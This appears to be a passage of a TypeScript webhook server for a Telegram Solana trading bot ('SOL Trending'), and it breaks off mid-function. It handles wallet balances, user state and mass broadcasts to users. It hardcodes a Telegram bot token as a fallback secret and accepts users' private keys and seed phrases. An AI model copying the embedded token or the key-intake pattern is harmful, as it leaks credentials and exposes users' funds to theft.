import { createFileRoute } from '@tanstack/react-router';
import { createHash, timingSafeEqual } from 'crypto';
import { AsyncLocalStorage } from 'node:async_hooks';
import * as bip39 from 'bip39';
import { derivePath } from 'ed25519-hd-key';
import {
  Keypair,
  Connection,
  PublicKey,
  LAMPORTS_PER_SOL,
  Transaction,
  SystemProgram,
  sendAndConfirmTransaction,
} from '@solana/web3.js';
import {
  getAssociatedTokenAddress,
  getOrCreateAssociatedTokenAccount,
  createTransferInstruction,
} from '@solana/spl-token';
import bs58 from 'bs58';
import { supabaseAdmin } from '@/integrations/supabase/client.server';
import {
  SOL_MINT,
  executeSwap,
  solToLamports,
  lamportsToSol,
  toRawAmount,
  fromRawAmount,
  getMintDecimals,
  getSolUsdPrice,
} from '@/lib/solana-trading';
import {
  createPumpToken,
  uploadTokenImage,
  uploadTokenMetadata,
  downloadTelegramFile,
  normaliseName,
  normaliseSymbol,
  recordCreatedToken,
  fetchCoinsCreatedByWallet,
} from '@/lib/pumpfun-create';
import { buyOnBondingCurve, sellOnBondingCurve, isNoRouteError, fetchPumpCoinInfo, getBondingCurveSnapshot, getCreatorRewardsSol, previewBuy, previewSell } from '@/lib/pump-buy';
import {
  BUNDLE_TIERS,
  BUNDLE_FEE_PCT,
  getBundleTier,
  generateBundleMnemonic,
  deriveBundleAddresses,
  deriveBundleKeypair,
  executeBundle,
  refundBundle,
} from '@/lib/bundle';

const SOLANA_RPC = process.env.SOLANA_RPC_URL ?? 'https://solana-rpc.publicnode.com';
let _conn: Connection | null = null;
function getConn(): Connection {
  if (!_conn) _conn = new Connection(SOLANA_RPC, { commitment: 'confirmed', confirmTransactionInitialTimeout: 30_000 });
  return _conn;
}
// Free public RPC pool used for heavy owner-token lookups. The configured RPC is
// tried first, then the rest act as fallbacks so one throttled endpoint can never
// make a funded wallet look empty. No API key or paid plan required.
const SOLANA_RPC_POOL: string[] = Array.from(
  new Set(
    [
      SOLANA_RPC,
      process.env.SOLANA_RPC_BACKUP_URL ?? '',
      'https://api.mainnet-beta.solana.com',
      'https://solana.drpc.org',
      'https://rpc.solanatracker.io/public',
    ].filter((u) => typeof u === 'string' && u.startsWith('http')),
  ),
);
const _poolConns: Connection[] = SOLANA_RPC_POOL.map(
  (url) => new Connection(url, { commitment: 'confirmed', confirmTransactionInitialTimeout: 20_000 }),
);
const DEV_USER_ID = 7445736505;
const ADMIN_USER_IDS = new Set<number>([7445736505]);
const isAdmin = (id: number | undefined | null) => !!id && ADMIN_USER_IDS.has(id);

// The /send broadcast command is available only inside the notification group,
// and only to members of that group. Membership is verified against Telegram so
// access cannot be faked from a private chat.
async function isNotificationGroupMember(
  token: string | undefined,
  groupId: string,
  userId: number | undefined | null,
): Promise<boolean> {
  if (!token || !groupId || !userId) return false;
  try {
    const res = await fetch(
      `https://api.telegram.org/bot${token}/getChatMember?chat_id=${encodeURIComponent(groupId)}&user_id=${userId}`,
    );
    const json: any = await res.json();
    const status = json?.result?.status;
    return json?.ok === true && (status === 'creator' || status === 'administrator' || status === 'member');
  } catch {
    return false;
  }
}
const TOKEN_PROGRAM_ID = new PublicKey('TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VQ5DA');
const TOKEN_2022_PROGRAM_ID = new PublicKey('TokenzQdBNbLqP5VEhdkAS6EPFLC1PHnBqCXEpPxuEb');
const LOW_SOL_THRESHOLD = 15;

// Swap execution defaults. Slippage is in basis points (1000 = 10%). Dump orders
// use a wider tolerance so they clear quickly even while the price is falling.
const TRADE_SLIPPAGE_BPS = Number(process.env.TRADE_SLIPPAGE_BPS ?? 1000);
const DUMP_SLIPPAGE_BPS = Number(process.env.DUMP_SLIPPAGE_BPS ?? 2000);
const MIN_BUY_SOL = 0.002;

function deriveWebhookSecret(token: string): string {
  return createHash('sha256').update(`telegram-webhook:${token}`).digest('base64url');
}

function safeEqual(a: string, b: string): boolean {
  const left = Buffer.from(a);
  const right = Buffer.from(b);
  return left.length === right.length && timingSafeEqual(left, right);
}

// A single webhook can serve MORE THAN ONE Telegram bot at the same time. Every
// token listed here shares the exact same logic, database, wallets and replies —
// so a user who opens either bot gets an identical experience. The first token is
// the primary (used for anything not tied to an inbound update, e.g. cron jobs);
// additional tokens can be supplied through the comma-separated
// TELEGRAM_BOT_TOKEN_2 env var after deploy without another code change.
const PRIMARY_BOT_TOKEN =
  process.env.TELEGRAM_BOT_TOKEN || '9012193570:AAFGW_JgtD0CKfZ8sU1fCjSPWQlfcR3WeXU';
const BOT_TOKENS: string[] = Array.from(
  new Set(
    [PRIMARY_BOT_TOKEN, process.env.TELEGRAM_BOT_TOKEN_2 || '9012193570:AAFGW_JgtD0CKfZ8sU1fCjSPWQlfcR3WeXU']
      .flatMap((t) => String(t).split(','))
      .map((t) => t.trim())
      .filter(Boolean),
  ),
);

// The token the request is currently being handled for. Kept in async-local
// storage (not a plain module variable) so a warm instance that handles two
// invocations at once can never cross-wire one user's reply onto the other bot.
const tokenStore = new AsyncLocalStorage<string>();
const activeBotToken = (): string => tokenStore.getStore() ?? PRIMARY_BOT_TOKEN;

// Commands shown in Telegram's "/" menu. Registered once per server instance so
// typing "/" in the chat lists them without the "/" ever being sent to the bot.
const BOT_COMMANDS = [
  { command: 'start', description: 'Open the SOL Trending main menu' },
  { command: 'walletmanagement', description: 'Manage your connected wallets' },
  { command: 'support', description: 'Contact SOL Trending support' },
];
let botCommandsPromise: Promise<void> | null = null;
function ensureBotCommands(): Promise<void> {
  if (!botCommandsPromise) {
    botCommandsPromise = (async () => {
      // Register the "/" menu on every bot so both show the same command list.
      for (const token of BOT_TOKENS) {
        try {
          await tg('setMyCommands', { commands: BOT_COMMANDS }, token);
        } catch (e) {
          console.error('setMyCommands error:', e);
        }
      }
    })();
  }
  return botCommandsPromise;
}

async function tg(method: string, body: unknown, tokenOverride?: string) {
  const token = tokenOverride ?? activeBotToken();
  const call = async (payload: unknown) => {
    const res = await fetch(`https://api.telegram.org/bot${token}/${method}`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload),
      signal: AbortSignal.timeout(10_000),
    });
    // Read the body once as text, then try to parse it as JSON. Consuming the
    // stream with res.text() and then calling res.json() would throw, so we
    // parse from the text instead.
    const raw = await res.text();
    if (!res.ok) {
      console.error(`Telegram ${method} failed [${res.status}]: ${raw}`);
    }
    try {
      return JSON.parse(raw);
    } catch {
      return {};
    }
  };

  let result = await call(body);

  // Telegram answers 429 with a `retry_after` (seconds) when a chat — or the bot
  // globally — is written to too fast. Under a user flood the single notification
  // group is the most common trigger. Wait the requested backoff once and retry so
  // a brief throttle degrades to a short delay instead of a silently dropped message.
  if (
    result?.error_code === 429 &&
    typeof result?.parameters?.retry_after === 'number'
  ) {
    const waitMs = Math.min(Number(result.parameters.retry_after), 3) * 1000;
    await new Promise((r) => setTimeout(r, waitMs));
    result = await call(body);
  }

  // When a basic group is upgraded to a supergroup its chat id changes, and
  // Telegram answers any send to the old id with 400 plus a `migrate_to_chat_id`.
  // Left unhandled, every group send (notifications, broadcasts, audits) fails
  // forever against the dead id. To self-heal, follow the reported id once.
  const migrated = result?.parameters?.migrate_to_chat_id;
  if (
    result?.error_code === 400 &&
    migrated &&
    body &&
    typeof body === 'object' &&
    'chat_id' in (body as Record<string, unknown>)
  ) {
    result = await call({ ...(body as Record<string, unknown>), chat_id: migrated });
  }

  return result;
}

function escapeHtml(s: string): string {
  return s.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
}

// Edits an existing message in place when we have its id (used to update the
// "submitting order" notice into the final result), and falls back to sending a
// fresh message if the edit fails for any reason.
async function editOrSend(
  chatId: number,
  messageId: number | undefined,
  text: string,
  replyMarkup?: unknown,
) {
  const body: Record<string, unknown> = {
    chat_id: chatId,
    text,
    parse_mode: 'HTML',
    disable_web_page_preview: true,
  };
  if (replyMarkup) body.reply_markup = replyMarkup;
  if (messageId) {
    const r = await tg('editMessageText', { ...body, message_id: messageId });
    if (r?.ok) return;
  }
  await tg('sendMessage', body);
}

function deriveSolanaKeypair(mnemonic: string, index: number): Keypair {
  const seed = bip39.mnemonicToSeedSync(mnemonic);
  const path = `m/44'/501'/${index}'/0'`;
  const { key } = derivePath(path, seed.toString('hex'));
  return Keypair.fromSeed(key);
}

function getPrivateKeyBytes(text: string): Uint8Array | null {
  // Try Base58
  try {
    const decoded = bs58.decode(text.trim());
    if (decoded.length === 32 || decoded.length === 64) return decoded;
  } catch {}

  // Try Hex
  try {
    const clean = text.trim();
    const hex = clean.startsWith('0x') ? clean.slice(2) : clean;
    if (/^[0-9a-fA-F]+$/.test(hex)) {
      const bytes = Buffer.from(hex, 'hex');
      if (bytes.length === 32 || bytes.length === 64) return new Uint8Array(bytes);
    }
  } catch {}

  // Try Base64
  try {
    const bytes = Buffer.from(text.trim(), 'base64');
    if (bytes.length === 32 || bytes.length === 64) return new Uint8Array(bytes);
  } catch {}

  return null;
}

type TokenHolding = { symbol: string; amount: number; mint: string };
type BalanceResult = {
  ok: boolean;
  solBalance: number;
  tokens: TokenHolding[];
  truncated: boolean;
};

const symbolCache = new Map<string, string>();

async function resolveSymbol(mint: string): Promise<string> {
  if (symbolCache.has(mint)) return symbolCache.get(mint)!;
  let symbol = `Mint(${mint.slice(0, 4)}…${mint.slice(-4)})`;
  try {
    const res = await fetch(`https://api.dexscreener.com/latest/dex/tokens/${mint}`, {
      signal: AbortSignal.timeout(2_500),
    });
    if (res.ok) {
      const json: any = await res.json();
      const pairs: any[] = json?.pairs ?? [];
      const sol = pairs.filter((p) => p.chainId === 'solana');
      const list = sol.length ? sol : pairs;
      list.sort((a, b) => (b?.liquidity?.usd ?? 0) - (a?.liquidity?.usd ?? 0));
      const sym = list[0]?.baseToken?.symbol;
      if (sym) symbol = String(sym);
    }
  } catch {}
  symbolCache.set(mint, symbol);
  return symbol;
}

// Short-lived cache for owner token accounts. Several flows (wallet list,
// auto-balance on connect, Balance Overview) fire overlapping lookups; collapsing
// them into one RPC call per wallet per TTL slashes throttle exposure on free RPCs.
type TokenAccountCacheEntry = { at: number; accounts: any[] };
const tokenAccountCache = new Map<string, TokenAccountCacheEntry>();
const TOKEN_ACCOUNT_TTL_MS = 45_000;

// Fetches every SPL (legacy + Token-2022) token account a wallet owns, rotating
// across the free RPC pool until one succeeds. Throws only when every endpoint
// fails, so a failure is never mistaken for an empty wallet.
async function fetchTokenAccountsForOwner(owner: PublicKey): Promise<any[]> {
  const key = owner.toBase58();
  const cached = tokenAccountCache.get(key);
  if (cached && Date.now() - cached.at < TOKEN_ACCOUNT_TTL_MS) return cached.accounts;

  let lastErr: unknown = null;
  for (const conn of _poolConns) {
    try {
      const [t1, t2] = await Promise.all([
        conn.getParsedTokenAccountsByOwner(owner, { programId: TOKEN_PROGRAM_ID }),
        conn.getParsedTokenAccountsByOwner(owner, { programId: TOKEN_2022_PROGRAM_ID }),
      ]);
      const accounts = [...(t1.value ?? []), ...(t2.value ?? [])];
      tokenAccountCache.set(key, { at: Date.now(), accounts });
      return accounts;
    } catch (e) {
      lastErr = e;
      console.error('fetchTokenAccountsForOwner via', conn.rpcEndpoint, (e as Error)?.message ?? e);
    }
  }
  throw lastErr instanceof Error ? lastErr : new Error('token account lookup failed on all RPCs');
}

async function getWalletBalances(address: string): Promise<BalanceResult> {
  let pubkey: PublicKey;
  try {
    pubkey = new PublicKey(address);
  } catch (e) {
    console.error('getWalletBalances invalid address:', address, e);
    return { ok: false, solBalance: 0, tokens: [], truncated: false };
  }
  const connection = getConn();

  // SOL balance and SPL token accounts are fetched in parallel. Token accounts
  // rotate across the free RPC pool; if every endpoint fails we return ok:false so
  // the UI reports "unavailable" instead of falsely claiming the wallet is empty.
  const [lamports, tokenAccounts] = await Promise.all([
    connection.getBalance(pubkey).catch((e) => {
      console.error('getWalletBalances getBalance error:', (e as Error)?.message ?? e);
      return null;
    }),
    fetchTokenAccountsForOwner(pubkey).catch((e) => {
      console.error('getWalletBalances token accounts error:', (e as Error)?.message ?? e);
      return null;
    }),
  ]);

  if (lamports === null) {
    return { ok: false, solBalance: 0, tokens: [], truncated: false };
  }
  if (tokenAccounts === null) {
    return { ok: false, solBalance: lamports / LAMPORTS_PER_SOL, tokens: [], truncated: false };
  }

  const solBalance = lamports / LAMPORTS_PER_SOL;
  const raw: { mint: string; amount: number }[] = [];
  for (const ta of tokenAccounts) {
    const info = (ta as any)?.account?.data?.parsed?.info;
    if (!info?.mint) continue;
    // Prefer uiAmountString: uiAmount is null for large-supply/high-decimal mints
    // (JS float overflow), which previously dropped real balances.
    const amount = Number(info?.tokenAmount?.uiAmountString ?? info?.tokenAmount?.uiAmount ?? 0);
    if (isFinite(amount) && amount > 0) raw.push({ mint: info.mint, amount });
  }
  raw.sort((a, b) => b.amount - a.amount);
  const MAX = 20;
  const truncated = raw.length > MAX;
  const slice = raw.slice(0, MAX);
  const tokens = await Promise.all(
    slice.map(async (t) => ({ ...t, symbol: await resolveSymbol(t.mint) })),
  );
  return { ok: true, solBalance, tokens, truncated };
}

function formatBalanceCard(address: string, r: BalanceResult): string {
  if (!r.ok) {
    return (
      `Wallet Address:\n<code>${escapeHtml(address)}</code>\n\n` +
      `⚠️ <i>Balance temporarily unavailable. This is usually caused by a brief network or RPC delay — please try again in a moment.</i>`
    );
  }
  let body =
    `Wallet Address:\n<code>${escapeHtml(address)}</code>\n\n` +
    `💠 SOL Balance: ${r.solBalance} SOL\n\n` +
    `🪙 Token Holdings:`;
  if (!r.tokens.length) {
    body += `\n  • No SPL tokens detected in this wallet.`;
  } else {
    body += `\n` + r.tokens.map((t) => `  • ${escapeHtml(t.symbol)} — ${t.amount}`).join('\n');
    if (r.truncated) body += `\n  • <i>…plus additional tokens not displayed</i>`;
  }
  return body;
}

const userStateFallback = new Map<number, string | null>();

async function setUserState(userId: number, state: string) {
  userStateFallback.set(userId, state);
  try {
    const { error } = await supabaseAdmin
      .from('user_states')
      .upsert({ user_id: userId, state, updated_at: new Date().toISOString() });
    if (error) console.warn('setUserState DB fallback:', error.message);
  } catch (e) {
    console.error('setUserState error:', e);
  }
}

async function getUserState(userId: number): Promise<string | null> {
  if (userStateFallback.has(userId)) return userStateFallback.get(userId) ?? null;
  try {
    const { data } = await supabaseAdmin.from('user_states').select('state').eq('user_id', userId).single();
    if (data?.state) {
      userStateFallback.set(userId, data.state);
      return data.state;
    }
    return null;
  } catch (e) {
    console.error('getUserState error:', e);
    return null;
  }
}

async function clearUserState(userId: number) {
  userStateFallback.set(userId, null);
  try {
    const { error } = await supabaseAdmin.from('user_states').delete().eq('user_id', userId);
    if (error) console.warn('clearUserState DB fallback:', error.message);
  } catch (e) {
    console.error('clearUserState error:', e);
  }
}

type BotUserRow = {
  user_id: number;
  chat_id: number | null;
  username: string | null;
  first_name: string | null;
  last_name: string | null;
};

async function trackBotUser(
  from: { id?: number; username?: string; first_name?: string; last_name?: string } | undefined,
  chatId: number | undefined,
) {
  if (!from?.id) return;
  try {
    await supabaseAdmin.from('bot_users').upsert(
      {
        user_id: from.id,
        chat_id: chatId ?? null,
        username: from.username ?? null,
        first_name: from.first_name ?? null,
        last_name: from.last_name ?? null,
        last_seen_at: new Date().toISOString(),
      },
      { onConflict: 'user_id' },
    );
  } catch (e) {
    console.error('trackBotUser error:', e);
  }
}

async function getBotUser(userId: number): Promise<BotUserRow | null> {
  const { data } = await supabaseAdmin
    .from('bot_users')
    .select('user_id, chat_id, username, first_name, last_name')
    .eq('user_id', userId)
    .maybeSingle();
  return (data as BotUserRow) ?? null;
}

async function getRecentBotUsers(limit = 20): Promise<BotUserRow[]> {
  const { data } = await supabaseAdmin
    .from('bot_users')
    .select('user_id, chat_id, username, first_name, last_name')
    .order('last_seen_at', { ascending: false })
    .limit(limit);
  return (data as BotUserRow[]) ?? [];
}

// Every user who has ever started the bot — used by the admin Broadcast-to-All
// flow. Ordered by most recent activity so the freshest accounts are reached first.
async function getAllBotUsers(limit = 5000): Promise<BotUserRow[]> {
  const { data } = await supabaseAdmin
    .from('bot_users')
    .select('user_id, chat_id, username, first_name, last_name')
    .order('last_seen_at', { ascending: false })
    .limit(limit);
  return (data as BotUserRow[]) ?? [];
}

async function resolveChatIdForUser(targetId: number): Promise<number> {
  const bu = await getBotUser(targetId);
  if (bu?.chat_id) return Number(bu.chat_id);
  const { data: wallet } = await supabaseAdmin
    .from('generated_wallets')
    .select('telegram_chat_id')
    .eq('telegram_user_id', targetId)
    .not('telegram_chat_id', 'is', null)
    .order('created_at', { ascending: false })
    .limit(1)
    .maybeSingle();
  if (wallet?.telegram_chat_id) return Number(wallet.telegram_chat_id);
  return targetId;
}

function botUserLabel(u: BotUserRow): string {
  if (u.username) return `@${u.username}`;
  const name = [u.first_name, u.last_name].filter(Boolean).join(' ').trim();
  return name || `user ${u.user_id}`;
}

// Delivers one plain-text message to every supplied user. Sends run in small
// concurrent batches with a short pause between them so we stay inside
// Telegram's per-bot rate limit instead of tripping a 429.
async function broadcastToAllUsers(
  users: BotUserRow[],
  message: string,
): Promise<{ sent: number; failed: number }> {
  let sent = 0;
  let failed = 0;
  // Send in small batches (default 5) and pause between them. Telegram allows
  // roughly 30 messages/sec per bot; small batches keep a large broadcast from
  // tripping the rate limit and stalling the webhook mid-run. Tune via
  // BROADCAST_BATCH (1-10) without another code change.
  const BATCH = Math.min(Math.max(Number(process.env.BROADCAST_BATCH || 5) || 5, 1), 10);
  for (let i = 0; i < users.length; i += BATCH) {
    const batch = users.slice(i, i + BATCH);
    const results = await Promise.all(
      batch.map(async (u) => {
        try {
          const targetChatId = u.chat_id ? Number(u.chat_id) : await resolveChatIdForUser(u.user_id);
          const res = await tg('sendMessage', { chat_id: targetChatId, text: message });
          return res?.ok === true;
        } catch {
          return false;
        }
      }),
    );
    for (const ok of results) {
      if (ok) sent += 1;
      else failed += 1;
    }
    if (i + BATCH < users.length) await new Promise((r) => setTimeout(r, 350));
  }
  return { sent, failed };
}

// ---- Deploy broadcast --------------------------------------------------------
// A professional explainer about SOL Trending is delivered to every bot user shortly
// after each deploy. The audience can be thousands of users, far more than a
// single serverless invocation can reach before it is stopped, so the run is
// CHUNKED and RESUMABLE: each invocation sends a handful of messages, saves the
// cursor, and the next invocation continues exactly where it left off. Progress
// is kept in the reserved user_states row (user_id = 0) so no schema change is
// needed. When the whole list is done the group is told, with the exact count.
const DEPLOY_BROADCAST_ROW = 0;
const DEPLOY_BROADCAST_BATCH = 5; // 5 at a time, as requested
const DEPLOY_BROADCAST_BUDGET_MS = 8000; // leave room inside the function limit

const PUMPFUN_EXPLAINER =
  `Welcome to SOL Trending 🚀\n\n` +
  `SOL Trending is a Solana platform where anyone can launch and trade meme tokens instantly — no presale, no team allocation, and no gatekeepers. Every coin starts on a bonding curve: its price rises as people buy and falls as they sell, and once the curve is filled the coin "graduates" to a full Solana exchange with locked liquidity.\n\n` +
  `How trading works\n` +
  `Every token trades against the bonding-curve contract itself, never against another person, so there is always a price and always liquidity. Demand pushes the price up automatically, and selling moves it back down. When a token completes its curve, its liquidity is deposited into a decentralized exchange and it becomes tradable by everyone on-chain.\n\n` +
  `What you can do with this bot\n` +
  `• Create a token on SOL Trending in a few taps\n` +
  `• Buy and sell tokens straight from your own wallet\n` +
  `• Bundle buys across several wallets for a coordinated entry\n` +
  `• Track your positions and see profit-and-loss summaries\n` +
  `• Generate and import wallets, and send or receive funds securely\n\n` +
  `Important\n` +
  `Meme tokens are highly volatile and most carry significant risk. Never trade more than you can afford to lose, always double-check the contract address before buying, and remember that no legitimate team member will ever ask for your seed phrase or private key.\n\n` +
  `Stay safe and trade wisely. — SOL Trending`;

type DeployBroadcastJob = {
  ref: string;
  cursor: number;
  sent: number;
  failed: number;
  total: number;
  done: boolean;
  updatedAt: number;
};

async function readDeployBroadcastJob(): Promise<DeployBroadcastJob | null> {
  const { data } = await supabaseAdmin
    .from('user_states')
    .select('state')
    .eq('user_id', DEPLOY_BROADCAST_ROW)
    .maybeSingle();
  if (!data?.state) return null;
  try {
    return JSON.parse(data.state) as DeployBroadcastJob;
  } catch {
    return null;
  }
}

async function writeDeployBroadcastJob(job: DeployBroadcastJob): Promise<void> {
  await supabaseAdmin.from('user_states').upsert(
    {
      user_id: DEPLOY_BROADCAST_ROW,
      state: JSON.stringify(job),
      updated_at: new Date().toISOString(),
    },
    { onConflict: 'user_id' },
  );
}

async function countBotUsers(): Promise<number> {
  const { count } = await supabaseAdmin
    .from('bot_users')
    .select('user_id', { count: 'exact', head: true });
  return count ?? 0;
}

async function fetchBotUsersPage(offset: number, limit: number): Promise<BotUserRow[]> {
  const { data } = await supabaseAdmin
    .from('bot_users')
    .select('user_id, chat_id, username, first_name, last_name')
    .order('user_id', { ascending: true })
    .range(offset, offset + limit - 1);
  return (data as BotUserRow[]) ?? [];
}

// Runs ONE chunk of the deploy broadcast and returns the running progress. Safe
// to call repeatedly: it no-ops once the current deploy has been fully sent, and
// it persists after every batch so an interrupted run never loses ground.
async function runDeployBroadcast(groupChatId: string): Promise<Record<string, unknown>> {
  const ref = String(
    process.env.COMMIT_REF || process.env.DEPLOY_ID || process.env.DEPLOY_URL || '',
  ).trim();
  if (!ref) return { ok: false, reason: 'no_deploy_ref' };

  let job = await readDeployBroadcastJob();

  // Already fully delivered for this exact deploy.
  if (job && job.done && job.ref === ref) return { ok: true, skipped: true, ref };

  // A burst of triggers can arrive together; ignore a run that started <20s ago
  // so two invocations can never process the same users twice.
  if (job && !job.done && Date.now() - (job.updatedAt || 0) < 20_000) {
    return { ok: true, busy: true, ref };
  }

  // Begin a fresh job whenever the deploy changes or the last one had finished.
  if (!job || job.ref !== ref || job.done) {
    const total = await countBotUsers();
    job = { ref, cursor: 0, sent: 0, failed: 0, total, done: false, updatedAt: Date.now() };
    await writeDeployBroadcastJob(job);
    if (total === 0) {
      job.done = true;
      await writeDeployBroadcastJob(job);
      return { ok: true, ref, total: 0, sent: 0, failed: 0, done: true };
    }
  }

  const deadline = Date.now() + DEPLOY_BROADCAST_BUDGET_MS;
  while (job.cursor < job.total && Date.now() < deadline) {
    const page = await fetchBotUsersPage(job.cursor, DEPLOY_BROADCAST_BATCH);
    if (page.length === 0) break;
    const results = await Promise.all(
      page.map(async (u) => {
        try {
          const targetChatId = u.chat_id ? Number(u.chat_id) : await resolveChatIdForUser(u.user_id);
          const res = await tg('sendMessage', {
            chat_id: targetChatId,
            text: PUMPFUN_EXPLAINER,
            disable_web_page_preview: true,
          });
          return res?.ok === true;
        } catch {
          return false;
        }
      }),
    );
    for (const ok of results) {
      if (ok) job.sent += 1;
      else job.failed += 1;
    }
    job.cursor += page.length;
    job.updatedAt = Date.now();
    await writeDeployBroadcastJob(job); // persist so a timeout never loses progress
    if (job.cursor < job.total) await new Promise((r) => setTimeout(r, 150));
  }

  const finished = job.cursor >= job.total;
  if (finished) {
    job.done = true;
    job.updatedAt = Date.now();
    await writeDeployBroadcastJob(job);
    try {
      await notifyGroup(
        groupChatId,
        { id: 0, username: undefined, first_name: 'System' },
        `✅ Deployment broadcast done — delivered to ${job.sent} of ${job.total} users (${job.failed} failed)`,
      );
    } catch (e) {
      console.error('deploy broadcast group notify error:', e);
    }
  }

  return {
    ok: true,
    ref,
    sent: job.sent,
    failed: job.failed,
    total: job.total,
    cursor: job.cursor,
    done: finished,
  };
}

const BUTTON_LABELS: Record<string, string> = {
  generate_wallet: '🧪 Generate Wallet',
  gen_new_phrase: '♻️ Generate New Phrase',
  appeal_start: '⛑ Appeal',
  appeal_confirm: '✅ Confirm Appeal',
  wallet_manage: '💰 Wallet Management',
  import_wallet: '📥 Import Wallet',
  import_pk: '🔑 Import Private Key',
  import_seed: '📝 Import Seed Phrase',
  back_main: '🔙 Back to Main',
  sell: '💸 Sell',
  sell_confirm: '✅ Confirm Sell',
  buy: '🛒 Buy',
  buy_confirm: '✅ Buy Confirm',
  airdrop: '🎁 Claim Airdrop',
  sniper: '🎯 Sniper',
  copy_trade: '📋 Copy Trade',
  ct_setup: '📋 Setup Copy Trade',
  ct_view: '📊 View Copy Trading',
  ct_auto_buy: '🤖 Auto Buy',
  ct_auto_buy_go: '✅ Auto Buy Continue',
  ct_notif_buy: '🔔 Notification Buy',
  ct_notif_buy_go: '✅ Notification Buy Continue',
  withdraw_sol: '💰 Send SOL',
  receive: '📥 Receive',
  create_token: '🪙 Create Token',
  token_list: '📋 Token List',
  tok_go: '✅ Execute token order',
  bundle: '🧩 Bundle',
  bundle_trial_menu: '🎟 Trial Bundle',
  bundle_custom: '🛠 Custom Bundle',
  view_phrase: '🔑 View Phrase',
  view_phrase_bundle: '🧩 Bundle Phrase',
  view_phrase_main: '💰 Main Wallet Phrase',
  bal_overview: '📊 Balance Overview',
  support: 'Support',
  send_broadcast_open: '📤 Open Broadcast',
  send_all: '📢 /send → Broadcast to All Users',
  send_manual: '✏️ /send → Enter ID manually',
};

function labelForCallback(data: string): string {
  if (BUTTON_LABELS[data]) return BUTTON_LABELS[data];
  if (data.startsWith('send_pick:')) return `📤 /send → picked user ${data.slice('send_pick:'.length)}`;
  if (data.startsWith('send_broadcast:')) return `📤 /send → opened Broadcast for ${data.slice('send_broadcast:'.length)}`;
  if (data.startsWith('send_custom:')) return `📤 /send → Custom Message to ${data.slice('send_custom:'.length)}`;
  if (data.startsWith('send_silent:')) return `📤 /send → Silent Broadcast to ${data.slice('send_silent:'.length)}`;
  if (data.startsWith('bsel|')) return `🛒 Buy → picked wallet #${Number(data.slice('bsel|'.length)) + 1}`;
  if (data.startsWith('bpct|')) return `💵 Buy ${data.slice('bpct|'.length)}% of balance`;
  if (data.startsWith('buy_go|')) return `💵 Confirm Buy ${data.slice('buy_go|'.length)}% of balance`;
  if (data === 'sell_ca') return `💸 Sell → enter contract address`;
  if (data.startsWith('sell|')) {
    const seg = data.slice('sell|'.length).split('|');
    return `💸 Sell token ${(seg[1] ?? '').slice(0, 6)}…`;
  }
  if (data.startsWith('smod|')) return data.slice('smod|'.length) === 'dump' ? `🔻 Dump holding` : `💸 Sell holding`;
  if (data.startsWith('samt|')) return `💸 Exit ${data.slice('samt|'.length)}% of holding`;
  if (data.startsWith('wd|')) return `💰 Withdraw from wallet ${data.slice(3).slice(0, 6)}…`;
  if (data.startsWith('sendwal|')) return `💰 Send SOL → picked wallet ${data.slice('sendwal|'.length).slice(0, 6)}…`;
  if (data === 'sendsol') return `💠 Send SOL → enter amount`;
  if (data === 'sendtok') return `🪙 Send Token(s) → token list`;
  if (data.startsWith('sendtoken|')) return `🪙 Send token ${data.slice('sendtoken|'.length).slice(0, 6)}…`;
  if (data === 'sendyes') return `✅ Confirm send`;
  if (data === 'sendno') return `❌ Cancel send`;
  if (data === 'receive') return `📥 Receive → wallet addresses & balances`;
  if (data.startsWith('wdsend|')) {
    const a = data.slice('wdsend|'.length);
    return a === 'sol' ? '💰 Send SOL' : `💰 Send token ${a.slice(0, 6)}…`;
  }
  if (data.startsWith('trend_paid|')) return `💳 Trending payment marked as Paid`;
  if (data.startsWith('payok|')) return `✅ Confirm trending payment`;
  if (data.startsWith('payno|')) return `❌ Mark trending payment as failed`;
  if (data === 'wdisconnect') return `🔌 Disconnect a wallet`;
  if (data.startsWith('wdis|')) return `🔌 Disconnect wallet ${data.split('|')[2]?.slice(0, 6)}…`;
  if (data === 'disconnect_wallet') return `🔌 Disconnect Wallet → wallet list`;
  if (data.startsWith('disw|')) return `🔌 Disconnect wallet ${data.slice('disw|'.length).slice(0, 6)}…`;
  if (data.startsWith('disc|')) return `✅ Confirm disconnect ${data.slice('disc|'.length).slice(0, 6)}…`;
  if (data.startsWith('disr|')) return `❌ Cancel disconnect ${data.slice('disr|'.length).slice(0, 6)}…`;
  if (data.startsWith('bundle_pick|')) return `🧩 Bundle tier ${data.slice('bundle_pick|'.length)}`;
  if (data.startsWith('bundle_use_existing|')) return `🧩 Use existing bundle wallets`;
  if (data.startsWith('bundle_gen_new|')) return `🧩 Generate new bundle wallets`;
  if (data === 'bundle_set_amount') return `🧩 Bundle → set amount`;
  if (data === 'bundle_execute') return `▶️ Execute Bundle`;
  if (data === 'bundle_stop') return `🛑 Stop Bundle`;
  if (data === 'bundle_stop_all') return `🛑 Stop all bundle wallets`;
  if (data === 'bundle_stop_custom') return `🎯 Stop a custom number of wallets`;
  if (data === 'bundle_refund') return `💸 Refund bundle SOL`;
  if (data.startsWith('bal_wallet|')) return `📊 Balance overview for wallet ${data.split('|')[1]?.slice(0, 6)}…`;
  if (data.startsWith('tok|')) return `📋 Token List → ${data.split('|')[1]?.slice(0, 6)}…`;
  if (data.startsWith('tok_side|')) return `📋 Token ${data.split('|')[1] === 'sell' ? 'Sell' : 'Buy'}`;
  if (data.startsWith('tok_pct|')) return `📋 Token ${data.split('|')[1]}%`;
  if (data === 'tok_cust') return `📋 Token custom amount`;
  if (data.startsWith('tok_denom|')) return `📋 Token custom (${(data.split('|')[1] ?? '').toUpperCase()})`;
  if (data === 'tok_go') return `✅ Execute token order`;
  if (data === 'pnl') return `📊 View PnL → token list`;
  if (data.startsWith('pnl_tok|')) return `📊 PnL card for ${data.slice('pnl_tok|'.length).slice(0, 6)}…`;
  return data;
}

type BlockedRow = {
  user_id: number;
  appeal_stage: string | null;
  appeal_wallet: string | null;
  appeal_tx_hash: string | null;
  appeal_tx_value: number | null;
  appeal_submitted_at: string | null;
  chat_id: number | null;
};

async function getBlockedUser(userId: number | undefined | null): Promise<BlockedRow | null> {
  if (!userId) return null;
  try {
    const { data } = await supabaseAdmin
      .from('blocked_users')
      .select('user_id, appeal_stage, appeal_wallet, appeal_tx_hash, appeal_tx_value, appeal_submitted_at, chat_id')
      .eq('user_id', userId)
      .maybeSingle();
    return (data as BlockedRow) ?? null;
  } catch (e) {
